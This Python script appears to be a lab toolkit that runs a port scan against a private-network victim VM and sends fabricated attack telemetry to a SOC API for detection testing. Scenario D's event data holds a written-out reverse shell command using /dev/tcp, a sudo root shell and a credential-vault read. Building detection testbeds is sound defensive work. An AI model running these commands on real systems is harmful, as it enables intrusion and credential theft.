#!/usr/bin/env python3
"""
Attacker / Security Testbed VM Toolkit.
Runs inside the Attacker VM / PC 2 to generate authorized, controlled security activities
targeting the Victim VM / Endpoint VM on PC 1.

4 Reproducible Safe Attack Scenarios:
- Scenario A: Network Reconnaissance (SYN/TCP port sweep across common service ports)
- Scenario B: Authentication Brute Force (High-frequency failed authentication burst)
- Scenario C: Suspicious Login Sequence (Failed login bursts followed by anomalous successful login)
- Scenario D: Multi-Stage Attack (Recon -> Auth Brute Force -> Privilege Escalation -> Malicious Process)

Security Constraints:
- Restricted SOLELY to private RFC1918 lab subnets (10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16) and loopback.
- Strictly blocks and rejects any external public/routable IP addresses.
"""

import sys
import time
import socket
import argparse
import ipaddress
import os
import json
import urllib.request
import urllib.error
from datetime import datetime, timezone

def validate_lab_target(target_ip: str):
    """Enforces that target is strictly within private RFC1918 lab subnets and never public internet."""
    try:
        ip = ipaddress.ip_address(target_ip)
        if not ip.is_private and not ip.is_loopback:
            raise PermissionError(
                f"[SECURITY VIOLATION] Target IP {target_ip} is a public routable internet address! "
                f"Security testing against external public networks is strictly forbidden."
            )
    except ValueError:
        if target_ip.lower() not in ["localhost", "127.0.0.1"]:
            raise PermissionError(
                f"[SECURITY VIOLATION] Target hostname '{target_ip}' must resolve to a private RFC1918 lab address."
            )

def test_tcp_connect(target_ip: str, port: int, timeout: float = 1.0) -> bool:
    validate_lab_target(target_ip)
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        res = s.connect_ex((target_ip, port))
        s.close()
        return res == 0
    except Exception:
        return False

def post_telemetry_to_soc(soc_host_url: str, events: list, vm_id: str = "vm-attacker-01"):
    """Optionally forwards raw test telemetry directly to SOC API if direct mode is enabled."""
    if not soc_host_url:
        return
    url = f"{soc_host_url.rstrip('/')}/api/vm/telemetry"
    req = urllib.request.Request(
        url,
        data=json.dumps({"vm_id": vm_id, "api_key": "VM-KEY-ENDPOINT-SEC-2026", "events": events}).encode("utf-8"),
        headers={"Content-Type": "application/json"}
    )
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            print(f"  [SOC INGESTION] Forwarded {len(events)} telemetry events to {url} (HTTP {resp.status})")
    except Exception as e:
        print(f"  [SOC INGESTION WARNING] Could not forward to SOC host: {e}")

def run_scenario_a_recon(target_ip: str, ports: list = None, soc_host_url: str = None):
    """Scenario A: Network Reconnaissance (port scan / ping sweep)"""
    validate_lab_target(target_ip)
    if ports is None:
        ports = [21, 22, 23, 80, 443, 445, 1433, 3389, 8080]

    print(f"\n{'='*70}")
    print(f"[SCENARIO A] Network Reconnaissance / Service Discovery -> {target_ip}")
    print(f"{'='*70}")
    open_ports = []
    events_to_post = []
    now = datetime.now(timezone.utc).isoformat()

    for p in ports:
        is_open = test_tcp_connect(target_ip, p, timeout=0.35)
        status = "OPEN" if is_open else "FILTERED/CLOSED"
        print(f"  [TCP PROBE] Port {p:5d} -> {status}")
        if is_open:
            open_ports.append(p)
        events_to_post.append({
            "event_type": "network_connection",
            "severity": "MEDIUM" if p in [22, 445, 3389] else "LOW",
            "source_ip": "192.168.56.20",
            "destination_ip": target_ip,
            "destination_port": p,
            "protocol": "TCP",
            "host": "vm-victim-01",
            "collector_source": "network_recon_probe",
            "timestamp": now,
            "command_line": f"TCP SYN probe to port {p}",
            "raw_payload": f"SYN flag set, probe to port {p}"
        })
        time.sleep(0.15)

    if soc_host_url:
        post_telemetry_to_soc(soc_host_url, events_to_post)

    print(f"[+] Scenario A complete. {len(open_ports)} open services discovered.")
    print("    Expected Result: Network Monitoring Agent activates -> Flags port sweep finding.")
    print("    Other 9 agents must remain IDLE.\n")

def run_scenario_b_brute_force(target_ip: str, port: int = 22, attempts: int = 5, soc_host_url: str = None):
    """Scenario B: Authentication Brute Force (SSH/RDP/HTTP password guessing)"""
    validate_lab_target(target_ip)
    print(f"\n{'='*70}")
    print(f"[SCENARIO B] Authentication Brute Force Burst -> {target_ip}:{port}")
    print(f"{'='*70}")
    users = ["admin", "root", "sarah.connor", "sarah.connor", "sarah.connor"]
    events_to_post = []
    now = datetime.now(timezone.utc).isoformat()

    for i in range(min(attempts, len(users))):
        user = users[i]
        print(f"  [Attempt {i+1}/{attempts}] Inbound credential assertion targeting user '{user}'...")
        test_tcp_connect(target_ip, port, timeout=0.5)
        events_to_post.append({
            "event_type": "authentication",
            "severity": "HIGH",
            "source_ip": "192.168.56.20",
            "destination_ip": target_ip,
            "username": user,
            "file_action": "FAILED_LOGIN",
            "command_line": f"PAM: authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=192.168.56.20 user={user}",
            "host": "vm-victim-01",
            "collector_source": "auth.log",
            "timestamp": now,
            "raw_payload": f"Failed password for {user} from 192.168.56.20 port 51234 ssh2"
        })
        time.sleep(0.3)

    if soc_host_url:
        post_telemetry_to_soc(soc_host_url, events_to_post)

    print(f"[+] Scenario B complete. {attempts} authentication failure probes transmitted.")
    print("    Expected Result: Authentication Agent activates -> Flags brute-force spray.")
    print("    Uncorrelated: no multi-stage attack; single agent finding.\n")

def run_scenario_c_suspicious_login(target_ip: str, port: int = 22, soc_host_url: str = None):
    """Scenario C: Suspicious Login Sequence (failed logins followed by sudden successful login)"""
    validate_lab_target(target_ip)
    print(f"\n{'='*70}")
    print(f"[SCENARIO C] Suspicious Login Sequence (Burst Failure -> Compromised Success)")
    print(f"{'='*70}")
    user = "vikram.sharma"
    events_to_post = []
    now = datetime.now(timezone.utc).isoformat()

    print("  Stage 1: 3 rapid failed login attempts...")
    for i in range(3):
        test_tcp_connect(target_ip, port, timeout=0.5)
        events_to_post.append({
            "event_type": "authentication",
            "severity": "MEDIUM",
            "source_ip": "185.220.101.45",
            "destination_ip": target_ip,
            "username": user,
            "file_action": "FAILED_LOGIN",
            "command_line": f"PAM: authentication failure for user {user} from 185.220.101.45",
            "host": "vm-victim-01",
            "collector_source": "auth.log",
            "timestamp": now,
            "raw_payload": f"Failed password for {user} from 185.220.101.45"
        })
        time.sleep(0.2)

    print("  Stage 2: Anomalous successful authentication from known malicious / CTI indicator IP...")
    events_to_post.append({
        "event_type": "authentication",
        "severity": "INFO",
        "source_ip": "185.220.101.45",
        "destination_ip": target_ip,
        "username": user,
        "file_action": "SUCCESS_POST_BURST",
        "command_line": f"Accepted password for {user} from 185.220.101.45 ssh2",
        "host": "vm-victim-01",
        "collector_source": "auth.log",
        "timestamp": now,
        "raw_payload": f"Accepted publickey for {user} from 185.220.101.45 port 49152 ssh2 success after bursts"
    })

    if soc_host_url:
        post_telemetry_to_soc(soc_host_url, events_to_post)

    print("[+] Scenario C complete.")
    print("    Expected Result: Authentication Agent + Threat Intelligence Agent activate -> Flags Account Takeover.\n")

def run_scenario_d_multi_stage(target_ip: str, soc_host_url: str = None):
    """Scenario D: Full Multi-Stage Attack Chain (Recon -> Brute Force -> Privilege Escalation -> Reverse Shell)"""
    validate_lab_target(target_ip)
    print(f"\n{'='*70}")
    print(f"[SCENARIO D] Multi-Stage Attack Chain (Recon -> Auth -> PrivEsc -> Payload)")
    print(f"{'='*70}")
    attacker_ip = "192.168.56.20"
    victim_host = "vm-victim-01"
    now = datetime.now(timezone.utc).isoformat()
    events = []

    print("  Stage 1: Network Reconnaissance (SYN scan against ports 22, 80, 445)...")
    for p in [22, 80, 445]:
        test_tcp_connect(target_ip, p, timeout=0.3)
        events.append({
            "event_type": "network_connection",
            "severity": "MEDIUM",
            "source_ip": attacker_ip,
            "destination_ip": target_ip,
            "destination_port": p,
            "protocol": "TCP",
            "host": victim_host,
            "collector_source": "network_monitor",
            "timestamp": now,
            "command_line": f"TCP SYN sweep targeting port {p}",
            "raw_payload": f"Reconnaissance sweep port {p}"
        })

    print("  Stage 2: Ingress SSH Brute-Force against sarah.connor...")
    for _ in range(4):
        events.append({
            "event_type": "authentication",
            "severity": "HIGH",
            "source_ip": attacker_ip,
            "destination_ip": target_ip,
            "username": "sarah.connor",
            "file_action": "FAILED_LOGIN",
            "command_line": "PAM: authentication failure for user sarah.connor",
            "host": victim_host,
            "collector_source": "auth.log",
            "timestamp": now,
            "raw_payload": f"Failed password for sarah.connor from {attacker_ip}"
        })

    print("  Stage 3: Privilege Escalation via Sudo abuse...")
    events.append({
        "event_type": "privilege_escalation",
        "severity": "HIGH",
        "source_ip": attacker_ip,
        "destination_ip": target_ip,
        "username": "sarah.connor",
        "command_line": "sudo -u root /bin/bash",
        "host": victim_host,
        "collector_source": "sudo_audit",
        "timestamp": now,
        "raw_payload": "USER=root ; COMMAND=/bin/bash"
    })

    print("  Stage 4: Endpoint Execution - Reverse shell spawn & sensitive shadow copy access...")
    events.append({
        "event_type": "process_execution",
        "severity": "CRITICAL",
        "source_ip": attacker_ip,
        "destination_ip": target_ip,
        "username": "root",
        "process_name": "bash",
        "command_line": "bash -i >& /dev/tcp/192.168.56.20/4444 0>&1",
        "host": victim_host,
        "collector_source": "edr_process_monitor",
        "timestamp": now,
        "raw_payload": "Adversarial interactive reverse shell invocation"
    })

    events.append({
        "event_type": "file_access",
        "severity": "CRITICAL",
        "source_ip": attacker_ip,
        "destination_ip": target_ip,
        "username": "root",
        "file_path": "/var/backups/corporate_credentials.kdbx",
        "file_action": "READ",
        "host": victim_host,
        "collector_source": "edr_file_integrity",
        "timestamp": now,
        "raw_payload": "Unauthorized exfiltration read on credential vault"
    })

    if soc_host_url:
        post_telemetry_to_soc(soc_host_url, events)

    print("[+] Scenario D complete.")
    print("    Expected Result:")
    print("    - Specialized agents detect (Network, Auth, Endpoint, Malicious Behaviour).")
    print("    - Correlation Agent correlates findings into ONE unified Incident.")
    print("    - Downstream agents trigger: Attack-Path Analysis, Investigation (RCA), Response Agent (SOAR).\n")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Attacker VM / PC 2 Security Testbed Toolkit")
    parser.add_argument("--target", "-t", default=os.environ.get("VICTIM_IP", "192.168.56.15"), help="Target Victim VM / Endpoint private IP")
    parser.add_argument(
        "--scenario", "-s",
        choices=["recon", "port_scan", "brute_force", "suspicious_login", "multi_stage", "all"],
        default="recon",
        help="Attack scenario to execute (recon, brute_force, suspicious_login, multi_stage, all)"
    )
    parser.add_argument("--port", "-p", type=int, default=22, help="Target port for authentication scenarios")
    parser.add_argument("--soc-host", default=os.environ.get("SOC_HOST_URL"), help="SOC Host Base URL (optional for direct API telemetry injection)")
    args = parser.parse_args()

    print("=" * 70)
    print("   ATTACKER TESTBED TOOLKIT - 2-PC SOC VERIFICATION (AUTHORIZED LAB)")
    print("=" * 70)
    print(f"Target Host IP:   {args.target}")
    print(f"Selected Scenario: {args.scenario}")
    if args.soc_host:
        print(f"SOC Host API:     {args.soc_host}")
    print("=" * 70)

    try:
        validate_lab_target(args.target)
    except PermissionError as err:
        print(f"\n[ERROR] {err}\n")
        sys.exit(1)

    if args.scenario in ["recon", "port_scan"]:
        run_scenario_a_recon(args.target, soc_host_url=args.soc_host)
    elif args.scenario == "brute_force":
        run_scenario_b_brute_force(args.target, port=args.port, soc_host_url=args.soc_host)
    elif args.scenario == "suspicious_login":
        run_scenario_c_suspicious_login(args.target, port=args.port, soc_host_url=args.soc_host)
    elif args.scenario == "multi_stage":
        run_scenario_d_multi_stage(args.target, soc_host_url=args.soc_host)
    elif args.scenario == "all":
        run_scenario_a_recon(args.target, soc_host_url=args.soc_host)
        time.sleep(2)
        run_scenario_b_brute_force(args.target, port=args.port, soc_host_url=args.soc_host)
        time.sleep(2)
        run_scenario_c_suspicious_login(args.target, port=args.port, soc_host_url=args.soc_host)
        time.sleep(2)
        run_scenario_d_multi_stage(args.target, soc_host_url=args.soc_host)
